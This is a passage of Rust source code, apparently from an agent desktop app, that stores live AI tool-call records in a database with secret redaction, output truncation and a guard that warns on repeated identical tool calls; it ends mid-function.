use std::borrow::Cow;
use std::collections::{HashMap, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use af_desk_db::rusqlite::{Connection, OptionalExtension, params};
use af_desk_db::write::append_event_on_conn;
use af_desk_db::write_sessions::sync_item_search_by_id_on_conn;
use af_desk_db::{DbError, DeskDb};
use af_redact::{
    RedactedText, is_exact_redacted_marker, is_sensitive_key, redacted_marker, sha256_hex,
    strip_untrusted_control_and_bidi_chars,
};
use serde_json::{Map, Value, json};
use tokio::sync::mpsc::UnboundedReceiver;
use tokio::time::Instant;

use crate::event_hub::{Batch4State, sync_db_events_and_notify};
use crate::http_primitives::run_db;
use crate::providers::live_progress::{NormalizedItemStatus, NormalizedProgressEvent};
use crate::providers::tool_calls::{FileChange, NormalizedToolCall, ToolAction};
use crate::tool_approvals::RecordRedactor;

use super::bracket_fallback::shown_despite_open_brackets;
use super::known_secrets::KnownSecrets;
use super::{
    LivePersistOutcome, LiveProgressDrainReport, LiveTurnProgressProjector,
    is_terminal_item_status_str,
};

const ENDED_OUTPUT_CHARS: usize = 16_000;
const RUNNING_OUTPUT_CHARS: usize = 64_000;
const RUNNING_OUTPUT_INTERVAL: Duration = Duration::from_secs(1);
const REDACTION_WINDOW_BYTES: usize = 512 * 1024;
const TITLE_CHARS: usize = 80;
const ERROR_CHARS: usize = 300;
const MAX_ID_PART_CHARS: usize = 100;
const MAX_ROWS_PER_NOTICE: usize = 32;
const LOOP_GUARD_THRESHOLD: usize = 3;
const LOOP_GUARD_WINDOW: usize = 16;
const LOOP_GUARD_MAX_THREADS: usize = 16;
const LOOP_GUARD_MAX_ENTRIES: usize = 16;

#[derive(Debug, Clone, PartialEq, Eq)]
struct LoopEntry {
    call_digest: String,
    outcome_digest: String,
    count: usize,
    last_seq: u64,
    warned: bool,
}

#[derive(Debug)]
struct ThreadLoopState {
    thread_digest: String,
    entries: VecDeque<LoopEntry>,
    seq: u64,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct ToolCallLoopWarning {
    pub(super) tool_kind: &'static str,
    pub(super) tool_name: String,
    pub(super) thread_id: String,
    pub(super) repeat_count: usize,
}

#[derive(Debug, Default)]
pub(super) struct ToolCallLoopGuard {
    threads: VecDeque<ThreadLoopState>,
    warning_count: usize,
    #[cfg(test)]
    last_warning: Option<ToolCallLoopWarning>,
}

fn is_opaque_file_edit(call: &NormalizedToolCall) -> bool {
    matches!(
        &call.action,
        ToolAction::FileEdit { changes }
            if call.input.is_none() && changes.iter().any(|change| change.diff.is_none())
    )
}

fn sanitize_log_field(known_secrets: &KnownSecrets, raw: &str) -> String {
    let redacted = redact_text(known_secrets, raw);
    let cleaned = strip_untrusted_control_and_bidi_chars(&redacted, false);
    shorten(&cleaned, TITLE_CHARS)
}

fn format_loop_warning_log(
    known_secrets: &KnownSecrets,
    session_id: &str,
    turn_id: &str,
    warning: &ToolCallLoopWarning,
) -> String {
    let session = sanitize_log_field(known_secrets, session_id);
    let turn = sanitize_log_field(known_secrets, turn_id);
    let thread = sanitize_log_field(known_secrets, &warning.thread_id);
    let tool = sanitize_log_field(known_secrets, &warning.tool_name);
    format!(
        "tool_call_loop_warning session={session:?} turn={turn:?} thread={thread:?} tool_kind={} tool={tool:?} count={}",
        warning.tool_kind, warning.repeat_count,
    )
}

impl ToolCallLoopGuard {
    pub(super) fn observe(
        &mut self,
        thread_id: Option<&str>,
        call: &NormalizedToolCall,
        cwd: &Path,
        known_secrets: &KnownSecrets,
    ) -> Option<ToolCallLoopWarning> {
        if !call.status.is_terminal() || is_opaque_file_edit(call) {
            return None;
        }
        let thread_raw = thread_id.unwrap_or_default();
        let thread_digest = sha256_hex(thread_raw.as_bytes());
        let call_digest = call_digest(call, cwd);
        let outcome_digest = outcome_digest(call);
        let mut thread_state = self
            .threads
            .iter()
            .position(|state| state.thread_digest == thread_digest)
            .and_then(|pos| self.threads.remove(pos))
            .unwrap_or_else(|| ThreadLoopState {
                thread_digest,
                entries: VecDeque::new(),
                seq: 0,
            });
        thread_state.seq = thread_state.seq.saturating_add(1);
        let seq = thread_state.seq;
        let window_limit = u64::try_from(LOOP_GUARD_WINDOW).unwrap_or(u64::MAX);
        thread_state
            .entries
            .retain(|entry| seq.saturating_sub(entry.last_seq) <= window_limit);
        let mut entry = thread_state
            .entries
            .iter()
            .position(|item| item.call_digest == call_digest)
            .and_then(|pos| thread_state.entries.remove(pos))
            .unwrap_or_else(|| LoopEntry {
                call_digest: call_digest.clone(),
                outcome_digest: outcome_digest.clone(),
                count: 0,
                last_seq: seq,
                warned: false,
            });
        if entry.outcome_digest == outcome_digest {
            entry.count = entry.count.saturating_add(1);
        } else {
            entry.outcome_digest = outcome_digest;
            entry.count = 1;
            entry.warned = false;
        }
        entry.last_seq = seq;
        let warning = if entry.count >= LOOP_GUARD_THRESHOLD && !entry.warned {
            entry.warned = true;
            let warning = ToolCallLoopWarning {
                tool_kind: tool_kind(&call.action),
                tool_name: sanitize_log_field(known_secrets, &call.tool_name),
                thread_id: sanitize_log_field(known_secrets, thread_raw),
                repeat_count: entry.count,
            };
            self.warning_count = self.warning_count.saturating_add(1);
            #[cfg(test)]
            {
                self.last_warning = Some(warning.clone());
            }
            Some(warning)
        } else {
            None
        };
        while thread_state.entries.len() >= LOOP_GUARD_MAX_ENTRIES {
            thread_state.entries.pop_front();
        }
        thread_state.entries.push_back(entry);
        while self.threads.len() >= LOOP_GUARD_MAX_THREADS {
            self.threads.pop_front();
        }
        self.threads.push_back(thread_state);
        warning
    }

    pub(super) fn warning_count(&self) -> usize {
        self.warning_count
    }

    #[cfg(test)]
    pub(super) fn tracked_len(&self) -> usize {
        self.threads.iter().map(|state| state.entries.len()).sum()
    }

    #[cfg(test)]
    pub(super) fn tracked_threads_len(&self) -> usize {
        self.threads.len()
    }

    #[cfg(test)]
    pub(super) fn last_warning(&self) -> Option<&ToolCallLoopWarning> {
        self.last_warning.as_ref()
    }
}

pub(super) struct LiveToolCalls {
    cwd: PathBuf,
    known_secrets: Arc<KnownSecrets>,
    running_output_interval: Duration,
    rows: HashMap<String, ToolCallRow>,
    loop_guard: ToolCallLoopGuard,
    turn_closed: bool,
    rows_to_announce: usize,
}

struct ToolCallRow {
    item_id: String,
    thread_id: String,
    started_at: Instant,
    sent_at: Instant,
    sent: Option<Box<NormalizedToolCall>>,
    waiting: Option<Box<NormalizedToolCall>>,
    closed: bool,
}

struct QueuedToolCall {
    call: NormalizedToolCall,
    thread_id: String,
    known_item_id: Option<String>,
    duration_ms: Option<u64>,
}

impl ToolCallRow {
    fn holds_back(&self, call: &NormalizedToolCall, interval: Duration) -> bool {
        self.sent
            .as_deref()
            .is_some_and(|sent| call.only_adds_output_to(sent))
            && self.sent_at.elapsed() < interval
    }
}

pub(super) fn queued_tool_calls(
    first: NormalizedToolCall,
    queue: &mut UnboundedReceiver<NormalizedProgressEvent>,
) -> (Vec<NormalizedToolCall>, Option<NormalizedProgressEvent>) {
    let output_bytes = |call: &NormalizedToolCall| call.output.as_ref().map_or(0, String::len);
    let mut bytes = output_bytes(&first);
    let mut calls = vec![first];
    while calls.len() < MAX_ROWS_PER_NOTICE && bytes < REDACTION_WINDOW_BYTES {
        match queue.try_recv() {
            Ok(NormalizedProgressEvent::ToolCall(call)) => {
                bytes += output_bytes(&call);
                calls.push(*call);
            }
            Ok(other) => return (calls, Some(other)),
            Err(_) => break,
        }
    }
    (calls, None)
}

impl LiveToolCalls {
    pub(super) fn new(cwd: PathBuf, known_secrets: Arc<KnownSecrets>) -> Self {
        Self {
            cwd,
            known_secrets,
            running_output_interval: RUNNING_OUTPUT_INTERVAL,
            rows: HashMap::new(),
            loop_guard: ToolCallLoopGuard::default(),
            turn_closed: false,
            rows_to_announce: 0,
        }
    }

    #[cfg(any(test, feature = "test-support"))]
    pub(super) fn with_running_output_interval(mut self, interval: Duration) -> Self {
        self.running_output_interval = interval;
        self
    }

    pub(super) fn known_secrets(&self) -> &KnownSecrets {
        &self.known_secrets
    }

    pub(super) fn next_output_at(&self) -> Option<Instant> {
        self.rows
            .values()
            .filter(|row| row.waiting.is_some())
            .map(|row| row.sent_at + self.running_output_interval)
            .min()
    }

    fn writes_now(&self, call: &NormalizedToolCall) -> bool {
        !self.turn_closed
            && self.rows.get(&call.call_id).is_none_or(|row| {
                !row.closed
                    && row.sent.as_deref() != Some(call)
                    && !row.holds_back(call, self.running_output_interval)
            })
    }
}

impl LiveTurnProgressProjector {
    pub(super) async fn apply_tool_call(
        &mut self,
        db: &Arc<DeskDb>,
        call: Box<NormalizedToolCall>,
        report: &mut LiveProgressDrainReport,
    ) {
        if self.tool_calls.turn_closed {
            report.turn_closed_dropped_count = report.turn_closed_dropped_count.saturating_add(1);
            return;
        }
        if let Some(row) = self.tool_calls.rows.get_mut(&call.call_id) {
            if row.closed || row.sent.as_ref() == Some(&call) {
                return;
            }
            if row.holds_back(&call, self.tool_calls.running_output_interval) {
                row.waiting = Some(call);
                return;
            }
        }
        self.write_tool_calls(db, vec![*call], report).await;
    }

    pub(super) async fn apply_tool_calls(
        &mut self,
        db: &Arc<DeskDb>,
        calls: Vec<NormalizedToolCall>,
        report: &mut LiveProgressDrainReport,
    ) {
        let mut together: Vec<NormalizedToolCall> = Vec::new();
        for call in calls {
            let earlier = together
                .iter()
                .rfind(|earlier| earlier.call_id == call.call_id);
            let joins = match earlier {
                Some(earlier) => !earlier.status.is_terminal() && call.status.is_terminal(),
                None => self.tool_calls.writes_now(&call),
            };
            if joins {
                together.push(call);
                continue;
            }
            self.write_tool_calls(db, std::mem::take(&mut together), report)
                .await;
            self.apply_tool_call(db, Box::new(call), report).await;
        }
        self.write_tool_calls(db, together, report).await;
    }

    pub(super) async fn send_waiting_tool_output(
        &mut self,
        db: &Arc<DeskDb>,
        report: &mut LiveProgressDrainReport,
    ) {
        let waiting: Vec<Box<NormalizedToolCall>> = self
            .tool_calls
            .rows
            .values_mut()
            .filter_map(|row| row.waiting.take())
            .collect();
        for call in waiting {
            self.write_tool_calls(db, vec![*call], report).await;
        }
    }

    async fn write_tool_calls(
        &mut self,
        db: &Arc<DeskDb>,
        calls: Vec<NormalizedToolCall>,
        report: &mut LiveProgressDrainReport,
    ) {
        let one_by_one = self.write_together(db, calls, report).await;
        for call in one_by_one {
            self.write_together(db, vec![call], report).await;
        }
    }

    async fn write_together(
        &mut self,
        db: &Arc<DeskDb>,
        calls: Vec<NormalizedToolCall>,
        report: &mut LiveProgressDrainReport,
    ) -> Vec<NormalizedToolCall> {
        if calls.is_empty() {
            return calls;
        }
        let began = Instant::now();
        let mut writes: Vec<QueuedToolCall> = Vec::with_capacity(calls.len());
        for call in calls {
            let row = self.tool_calls.rows.get(&call.call_id);
            let earlier = writes
                .iter()
                .rfind(|earlier| earlier.call.call_id == call.call_id);
            let thread_id = row
                .map(|row| row.thread_id.clone())
                .or_else(|| earlier.map(|earlier| earlier.thread_id.clone()))
                .unwrap_or_else(|| self.started_parent_thread_id(call.parent_child_id.as_deref()));
            let duration_ms = row
                .map(|row| row.started_at)
                .or_else(|| earlier.map(|_| began))
                .filter(|_| call.status.is_terminal() && call.duration_ms.is_none())
                .and_then(|started| u64::try_from(started.elapsed().as_millis()).ok());
            writes.push(QueuedToolCall {
                known_item_id: row.map(|row| row.item_id.clone()),
                thread_id,
                duration_ms,
                call,
            });
        }
        let cwd = self.tool_calls.cwd.clone();
        let known_secrets = Arc::clone(&self.tool_calls.known_secrets);
        let session_id = self.session_id.clone();
        let turn_id = self.turn_id.clone();
        let signals = writes.len();
        let written = run_db(db, move |d| {
            let items = writes
                .iter()
                .map(|queued| {
                    let mut item = tool_call_item(&queued.call, &cwd, &known_secrets);
                    if let Some(duration_ms) = queued.duration_ms {
                        item.insert("durationMs".to_string(), json!(duration_ms));
                    }
                    item
                })
                .collect();
            let saved = persist_tool_calls_on_db(d, &session_id, &turn_id, &writes, items);
            Ok((writes, saved))
        })
        .await;
        let (writes, saved) = match written {
            Ok((writes, Ok(saved))) => (writes, saved),
            Ok((writes, Err(_))) if signals > 1 => {
                return writes.into_iter().map(|queued| queued.call).collect();
            }
            Ok((_, Err(err))) | Err(err) => {
                report.db_error_count = report.db_error_count.saturating_add(signals);
                report.last_db_error = Some(err.to_string());
                return Vec::new();
            }
        };
        for (queued, (outcome, item_id)) in writes.into_iter().zip(saved) {
            if outcome == LivePersistOutcome::TurnClosed {
                self.tool_calls.turn_closed = true;
                report.turn_closed_dropped_count =
                    report.turn_closed_dropped_count.saturating_add(1);
                continue;
            }
            let QueuedToolCall {
                call, thread_id, ..
            } = queued;
            let ended = call.status.is_terminal();
            let loop_warning = if outcome == LivePersistOutcome::Persisted && ended {
                self.tool_calls.loop_guard.observe(
                    Some(&thread_id),
                    &call,
                    &self.tool_calls.cwd,
                    &self.tool_calls.known_secrets,
                )
            } else {
                None
            };
            let row = self
                .tool_calls
                .rows
                .entry(call.call_id.clone())
                .or_insert_with(|| ToolCallRow {
                    item_id,
                    thread_id,
                    started_at: began,
                    sent_at: began,
                    sent: None,
                    waiting: None,
                    closed: false,
                });
            row.closed = ended || outcome == LivePersistOutcome::SkippedImmutable;
            row.sent = (!row.closed).then(|| Box::new(call));
            row.waiting = None;
            if outcome == LivePersistOutcome::Persisted {
                row.sent_at = Instant::now();
                report.persisted_count = report.persisted_count.saturating_add(1);
                self.tool_calls.rows_to_announce += 1;
            }
            if let Some(warning) = loop_warning {
                report.loop_warning_count = self.tool_calls.loop_guard.warning_count();
                eprintln!(
                    "{}",
                    format_loop_warning_log(
                        &self.tool_calls.known_secrets,
                        &self.session_id,
                        &self.turn_id,
                        &warning,
                    )
                );
            }
        }
        Vec::new()
    }

    pub(super) async fn announce_tool_calls(
        &mut self,
        db: &Arc<DeskDb>,
        realtime: &Arc<Batch4State>,
        more_are_queued: bool,
    ) {
        let rows = self.tool_calls.rows_to_announce;
        if rows == 0 || (more_are_queued && rows < MAX_ROWS_PER_NOTICE) {
            return;
        }
        self.tool_calls.rows_to_announce = 0;
        sync_db_events_and_notify(db, realtime).await;
    }
}

pub(super) fn redact_text(known: &KnownSecrets, raw: &str) -> String {
    let without_known = known.hide(raw);
    let raw: &str = &without_known;
    let redacted = RedactedText::redact(raw).into_inner();
    if redacted != redacted_marker(raw) {
        return redacted;
    }
    shown_despite_open_brackets(raw).unwrap_or(redacted)
}

pub(super) fn record_redactor(known: Arc<KnownSecrets>) -> RecordRedactor {
    Arc::new(move |name, input| {
        (
            redact_text(&known, name),
            redact_value(&known, &mut HashMap::new(), "", input),
        )
    })
}

fn redact_once<'a>(
    known: &KnownSecrets,
    seen: &mut HashMap<&'a str, String>,
    raw: &'a str,
) -> String {
    seen.entry(raw)
        .or_insert_with(|| redact_text(known, raw))
        .clone()
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum MarkerPolicy {
    Rehash,
    PreserveExisting,
}

pub fn redact_tool_record_text(raw: &str) -> String {
    redact_text(&KnownSecrets::default(), raw)
}

pub fn redact_tool_record_value(value: &Value) -> Value {
    let known = KnownSecrets::default();
    redact_value_inner(
        &known,
        &mut HashMap::new(),
        "",
        value,
        MarkerPolicy::PreserveExisting,
    )
}

fn redact_value<'a>(
    known: &KnownSecrets,
    seen: &mut HashMap<&'a str, String>,
    key: &str,
    value: &'a Value,
) -> Value {
    redact_value_inner(known, seen, key, value, MarkerPolicy::Rehash)
}

fn redact_value_inner<'a>(
    known: &KnownSecrets,
    seen: &mut HashMap<&'a str, String>,
    key: &str,
    value: &'a Value,
    marker_policy: MarkerPolicy,
) -> Value {
    let named_secret = is_sensitive_key(key);
    match value {
        Value::Null | Value::Bool(_) => value.clone(),
        Value::String(text) if named_secret => {
            if marker_policy == MarkerPolicy::PreserveExisting
                && (text == "[REDACTED]" || is_exact_redacted_marker(text))
            {
                value.clone()
            } else {
                Value::String(redacted_marker(text))
            }
        }
        Value::Number(_) | Value::Array(_) | Value::Object(_) if named_secret => {
            Value::String(redacted_marker(&value.to_string()))
        }
        Value::String(text) => Value::String(redact_once(known, seen, text)),
        Value::Number(number) => match known.hide(&number.to_string()) {
            Cow::Borrowed(_) => value.clone(),
            Cow::Owned(hidden) => Value::String(hidden),
        },
        Value::Array(items) => Value::Array(
            items
                .iter()
                .map(|item| redact_value_inner(known, seen, "", item, marker_policy))
                .collect(),
        ),
        Value::Object(fields) => {
            Value::Object(redact_fields_inner(known, seen, fields, marker_policy))
        }
    }
}

fn redact_fields<'a>(
    known: &KnownSecrets,
    seen: &mut HashMap<&'a str, String>,
    fields: &'a Map<String, Value>,
) -> Map<String, Value> {
    redact_fields_inner(known, seen, fields, MarkerPolicy::Rehash)
}

fn redact_fields_inner<'a>(
    known: &KnownSecrets,
    seen: &mut HashMap<&'a str, String>,
    fields: &'a Map<String, Value>,
    marker_policy: MarkerPolicy,
) -> Map<String, Value> {
    fields
        .iter()
        .map(|(key, value)| {
            (
                redact_once(known, seen, key),
                redact_value_inner(known, seen, key, value, marker_policy),
            )
        })
        .collect()
}

fn tool_call_item(
    call: &NormalizedToolCall,
    cwd: &Path,
    known: &KnownSecrets,
) -> Map<String, Value> {
    let running = !call.status.is_terminal();
    let limit = if running {
        RUNNING_OUTPUT_CHARS
    } else {
        ENDED_OUTPUT_CHARS
    };
    let shown_output = call.output.as_deref().map(|output| {
        if running {
            complete_lines(output)
        } else {
            output
        }
    });
    let window = shown_output.map(|output| redaction_window(output, running));
    let raw = raw_fields(call, cwd, window);
    let mut item = redact_fields(known, &mut HashMap::new(), &raw);

    let title = shorten(text_of(&item, "title"), TITLE_CHARS);
    item.insert("title".to_string(), Value::String(title));
    let redacted_output = text_of(&item, "output").to_string();
    item.remove("output");
    let output = if running {
        known.without_started_value(&redacted_output)
    } else {
        &redacted_output
    };
    if let (Some(all), Some(window)) = (shown_output, window)
        && !output.is_empty()
    {
        item.insert(
            "output".to_string(),
            output_preview(output, limit, running, window.len() < all.len(), all.len()),
        );
    }
    let shown = item
        .get("output")
        .and_then(|output| output.get("text"))
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    let reported = text_of(&item, "error").to_string();
    item.remove("error");
    if matches!(
        call.status,
        NormalizedItemStatus::Failed | NormalizedItemStatus::Declined
    ) {
        let message = [reported.as_str(), shown.as_str(), "Tool failed"]
            .into_iter()
            .map(|text| shorten(text, ERROR_CHARS))
            .find(|text| !text.is_empty());
        item.insert("error".to_string(), json!({ "message": message }));
    }
    item.insert("kind".to_string(), json!("tool_call"));
    item.insert("status".to_string(), json!(call.status.as_str()));
    item.insert("toolKind".to_string(), json!(tool_kind(&call.action)));
    if let Some(duration_ms) = call.duration_ms {
        item.insert("durationMs".to_string(), json!(duration_ms));
    }
    item
}

fn push_field(buf: &mut Vec<u8>, value: &str) {
    buf.extend_from_slice(&(value.len() as u64).to_be_bytes());
    buf.extend_from_slice(value.as_bytes());
}

fn push_opt_field(buf: &mut Vec<u8>, value: Option<&str>) {
    match value {
        Some(text) => {
            buf.push(1);
            push_field(buf, text);
        }
        None => buf.push(0),
    }
}

fn push_opt_u64(buf: &mut Vec<u8>, value: Option<u64>) {
    match value {
        Some(num) => {
            buf.push(1);
            buf.extend_from_slice(&num.to_be_bytes());
        }
        None => buf.push(0),
    }
}

fn push_opt_i64(buf: &mut Vec<u8>, value: Option<i64>) {
    match value {
        Some(num) => {
            buf.push(1);
            buf.extend_from_slice(&num.to_be_bytes());
        }
        None => buf.push(0),
    }
}

fn push_canonical_json(buf: &mut Vec<u8>, value: &Value) {
    match value {
        Value::Null => buf.push(b'n'),
        Value::Bool(flag) => {
            buf.push(b'b');
            buf.push(u8::from(*flag));
        }
        Value::Number(number) => {
            buf.push(b'd');
            push_field(buf, &number.to_string());
        }
        Value::String(text) => {
            buf.push(b's');
            push_field(buf, text);
        }
        Value::Array(items) => {
            buf.push(b'[');
            buf.extend_from_slice(&(items.len() as u64).to_be_bytes());
            for item in items {
                push_canonical_json(buf, item);
            }
        }
        Value::Object(fields) => {
            let mut entries: Vec<(&String, &Value)> = fields.iter().collect();
            entries.sort_by_key(|(key, _)| *key);
            buf.push(b'{');
            buf.extend_from_slice(&(entries.len() as u64).to_be_bytes());
            for (key, item) in entries {
                push_field(buf, key);
                push_canonical_json(buf, item);
            }
        }
    }
}

fn push_action_args(buf: &mut Vec<u8>, action: &ToolAction, cwd: &Path) {
    push_field(buf, tool_kind(action));
    match action {
        ToolAction::Command {
            command,
            cwd: folder,
            exit_code: _,
        } => {
            push_field(buf, command);
            let normalized_cwd = if !cwd.as_os_str().is_empty() || folder.is_some() {
                Some(full_path(cwd, folder.as_deref().unwrap_or(".")))
            } else {
                None
            };
            push_opt_field(buf, normalized_cwd.as_deref());
        }
        ToolAction::FileEdit { changes } => {
            buf.extend_from_slice(&(changes.len() as u64).to_be_bytes());
            for change in changes {
                push_field(buf, &full_path(cwd, &change.path));
                push_field(buf, change.change.as_str());
                let prev = change
                    .previous_path
                    .as_deref()
                    .map(|path| full_path(cwd, path));
                push_opt_field(buf, prev.as_deref());
                push_opt_field(buf, change.diff.as_deref());
            }
        }
        ToolAction::FileRead {
            path,
            start_line,
            end_line,
        } => {
            push_field(buf, &full_path(cwd, path));
            push_opt_u64(buf, *start_line);
            push_opt_u64(buf, *end_line);
        }
        ToolAction::Search { query, path } => {
            push_field(buf, query);
            let normalized_path = path.as_deref().map(|path| full_path(cwd, path));
            push_opt_field(buf, normalized_path.as_deref());
        }
        ToolAction::Web { url, query } => {
            push_opt_field(buf, url.as_deref());
            push_opt_field(buf, query.as_deref());
        }
        ToolAction::Mcp { server, tool } => {
            push_field(buf, server);
            push_field(buf, tool);
        }
        ToolAction::Browser { action, url } => {
            push_field(buf, action);
            push_opt_field(buf, url.as_deref());
        }
        ToolAction::Other => {}
    }
}

fn call_digest(call: &NormalizedToolCall, cwd: &Path) -> String {
    let mut buf = Vec::new();
    let normalized_name = call.tool_name.trim().to_ascii_lowercase();
    push_field(&mut buf, &normalized_name);
    push_action_args(&mut buf, &call.action, cwd);
    match &call.input {
        Some(input) => {
            buf.push(1);
            push_canonical_json(&mut buf, input);
        }
        None => buf.push(0),
    }
    sha256_hex(&buf)
}

fn outcome_digest(call: &NormalizedToolCall) -> String {
    let mut buf = Vec::new();
    push_field(&mut buf, call.status.as_str());
    let exit_code = match &call.action {
        ToolAction::Command { exit_code, .. } => *exit_code,
        ToolAction::FileEdit { .. }
        | ToolAction::FileRead { .. }
        | ToolAction::Search { .. }
        | ToolAction::Web { .. }
        | ToolAction::Mcp { .. }
        | ToolAction::Browser { .. }
        | ToolAction::Other => None,
    };
    push_opt_i64(&mut buf, exit_code);
    push_opt_field(&mut buf, call.error.as_deref());
    push_opt_field(&mut buf, call.output.as_deref());
    sha256_hex(&buf)
}

fn tool_kind(action: &ToolAction) -> &'static str {
    match action {
        ToolAction::Command { .. } => "command",
        ToolAction::FileEdit { .. } => "file_edit",
        ToolAction::FileRead { .. } => "file_read",
        ToolAction::Search { .. } => "search",
        ToolAction::Web { .. } => "web",
        ToolAction::Mcp { .. } => "mcp",
        ToolAction::Browser { .. } => "browser",
        ToolAction::Other => "other",
    }
}

fn raw_fields(call: &NormalizedToolCall, cwd: &Path, output: Option<&str>) -> Map<String, Value> {
    let known: Vec<(&str, Option<Value>)> = match &call.action {
        ToolAction::Command {
            command,
            cwd: folder,
            exit_code,
        } => vec![
            ("command", Some(json!(command))),
            (
                "cwd",
                (!cwd.as_os_str().is_empty() || folder.is_some())
                    .then(|| Value::String(full_path(cwd, folder.as_deref().unwrap_or(".")))),
            ),
            ("exitCode", exit_code.map(|code| json!(code))),
        ],
        ToolAction::FileEdit { changes } => {
            let changes = changes
                .iter()
                .map(|change| file_change_fields(change, cwd))
                .collect();
            vec![("changes", Some(Value::Array(changes)))]
        }
        ToolAction::FileRead {
            path,
            start_line,
            end_line,
        } => vec![
            ("path", Some(json!(full_path(cwd, path)))),
            ("startLine", start_line.map(|line| json!(line))),
            ("endLine", end_line.map(|line| json!(line))),
        ],
        ToolAction::Search { query, path } => vec![
            ("query", Some(json!(query))),
            (
                "path",
                path.as_ref().map(|path| json!(full_path(cwd, path))),
            ),
        ],
        ToolAction::Web { url, query } => vec![
            ("url", url.as_ref().map(|url| json!(url))),
            ("query", query.as_ref().map(|query| json!(query))),
        ],
        ToolAction::Mcp { server, tool } => {
            vec![("server", Some(json!(server))), ("tool", Some(json!(tool)))]
        }
        ToolAction::Browser { action, url } => vec![
            ("action", Some(json!(action))),
            ("url", url.as_ref().map(|url| json!(url))),
        ],
        ToolAction::Other => Vec::new(),
    };
    known
        .into_iter()
        .chain([
            ("toolName", Some(json!(call.tool_name))),
            ("title", Some(json!(call.title))),
            ("input", call.input.clone()),
            ("output", output.map(|text| json!(text))),
            ("error", call.error.as_ref().map(|text| json!(text))),
        ])
        .filter_map(|(key, value)| Some((key.to_string(), value?)))
        .collect()
}

fn file_change_fields(change: &FileChange, cwd: &Path) -> Value {
    let fields: Map<String, Value> = [
        ("path", Some(json!(full_path(cwd, &change.path)))),
        ("change", Some(json!(change.change.as_str()))),
        (
            "previousPath",
            change
                .previous_path
                .as_ref()
                .map(|path| json!(full_path(cwd, path))),
        ),
        ("diff", change.diff.as_ref().map(|diff| json!(diff))),
        ("additions", change.additions.map(|count| json!(count))),
        ("deletions", change.deletions.map(|count| json!(count))),
    ]
    .into_iter()
    .filter_map(|(key, value)| Some((key.to_string(), value?)))
    .collect();
    Value::Object(fields)
}

fn full_path(cwd: &Path, path: &str) -> String {
    if path.is_empty() || path.starts_with('~') {
        return path.to_string();
    }
    let full: PathBuf = cwd.join(path).components().collect();
    full.to_string_lossy().into_owned()
}

fn text_of<'a>(item: &'a Map<String, Value>, key: &str) -> &'a str {
    item.get(key).and_then(Value::as_str).unwrap_or_default()
}

fn shorten(text: &str, max_chars: usize) -> String {
    let line = text.trim().lines().next().unwrap_or_default();
    if line.chars().count() <= max_chars {
        return line.to_string();
    }
    let kept: String = line.chars().take(max_chars - 1).collect();
    format!("{kept}…")
}

fn complete_lines(output: &str) -> &str {
    output.rfind('\n').map_or("", |end| &output[..=end])
}

fn redaction_window(output: &str, from_end: bool) -> &str {
    if output.len() <= REDACTION_WINDOW_BYTES {
        return output;
    }
    let half = REDACTION_WINDOW_BYTES / 2;
    if from_end {
        let start = output.ceil_char_boundary(output.len() - REDACTION_WINDOW_BYTES);
        let tail = &output[start..];
        return tail
            .find('\n')
            .filter(|end| *end < half)
            .map_or(tail, |end| &tail[end + 1..]);
    }
    let head = &output[..output.floor_char_boundary(REDACTION_WINDOW_BYTES)];
    head.rfind('\n')
        .filter(|end| *end >= half)
        .map_or(head, |end| &head[..=end])
}

fn output_preview(
    redacted: &str,
    limit: usize,
    from_end: bool,
    already_cut: bool,
    total_bytes: usize,
) -> Value {
    let chars = redacted.chars().count();
    let truncated = already_cut || chars > limit;
    let text: String = if from_end {
        redacted.chars().skip(chars.saturating_sub(limit)).collect()
    } else if truncated {
        redacted
            .chars()
            .take(limit)
            .chain("\n...".chars())
            .collect()
    } else {
        redacted.to_string()
    };
    json!({ "text": text, "truncated": truncated, "totalBytes": total_bytes })
}

struct ToolCallWrite<'a> {
    session_id: &'a str,
    thread_id: &'a str,
    turn_id: &'a str,
    call_id: &'a str,
    known_item_id: Option<&'a str>,
    status: NormalizedItemStatus,
}

fn tool_call_item_id(turn_id: &str, call_id: &str, attempt: usize) -> String {
    let is_plain = call_id.len() <= MAX_ID_PART_CHARS
        && call_id
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.'));
    let call = if is_plain {
        call_id.to_string()
    } else {
        sha256_hex(call_id.as_bytes())
    };
    if attempt == 1 {
        format!("tool-{turn_id}-{call}")
    } else {
        format!("tool-{turn_id}-{attempt}-{call}")
    }
}

fn unused_item_id(conn: &Connection, write: &ToolCallWrite<'_>) -> Result<String, DbError> {
    let mut attempt = 1;
    loop {
        let item_id = tool_call_item_id(write.turn_id, write.call_id, attempt);
        let taken: bool = conn.query_row(
            "SELECT EXISTS (SELECT 1 FROM items WHERE session_id = ?1 AND id = ?2)",
            params![write.session_id, item_id],
            |row| row.get(0),
        )?;
        if !taken {
            return Ok(item_id);
        }
        attempt += 1;
    }
}

fn persist_tool_calls_on_db(
    db: &DeskDb,
    session_id: &str,
    turn_id: &str,
    calls: &[QueuedToolCall],
    items: Vec<Map<String, Value>>,
) -> Result<Vec<(LivePersistOutcome, String)>, DbError> {
    db.with_conn(|conn| {
        let tx = conn.unchecked_transaction()?;
        let turn_status: Option<String> = tx
            .query_row(
                "SELECT status FROM turns WHERE session_id = ?1 AND id = ?2 LIMIT 1",
                params![session_id, turn_id],
                |row| row.get(0),
            )
            .optional()?;
        if !matches!(turn_status.as_deref(), Some("running" | "starting")) {
            let closed = calls
                .iter()
                .map(|_| (LivePersistOutcome::TurnClosed, String::new()))
                .collect();
            return Ok(closed);
        }
        let mut saved: Vec<(LivePersistOutcome, String)> = Vec::with_capacity(calls.len());
        for (queued, item) in calls.iter().zip(items) {
            let known_item_id = queued.known_item_id.as_deref().or_else(|| {
                calls
                    .iter()
                    .zip(&saved)
                    .rfind(|(earlier, _)| earlier.call.call_id == queued.call.call_id)
                    .map(|(_, (_, item_id))| item_id.as_str())
            });
            let write = ToolCallWrite {
                session_id,
                thread_id: &queued.thread_id,
                turn_id,
                call_id: &queued.call.call_id,
                known_item_id,
                status: queued.call.status,
            };
            let written = persist_tool_call_row(&tx, &write, item)?;
            saved.push(written);
        }
        tx.commit()?;
        Ok(saved)
    })
}

fn persist_tool_call_row(
    tx: &Connection,
    write: &ToolCallWrite<'_>,
    mut item: Map<String, Value>,
) -> Result<(LivePersistOutcome, String), DbError> {
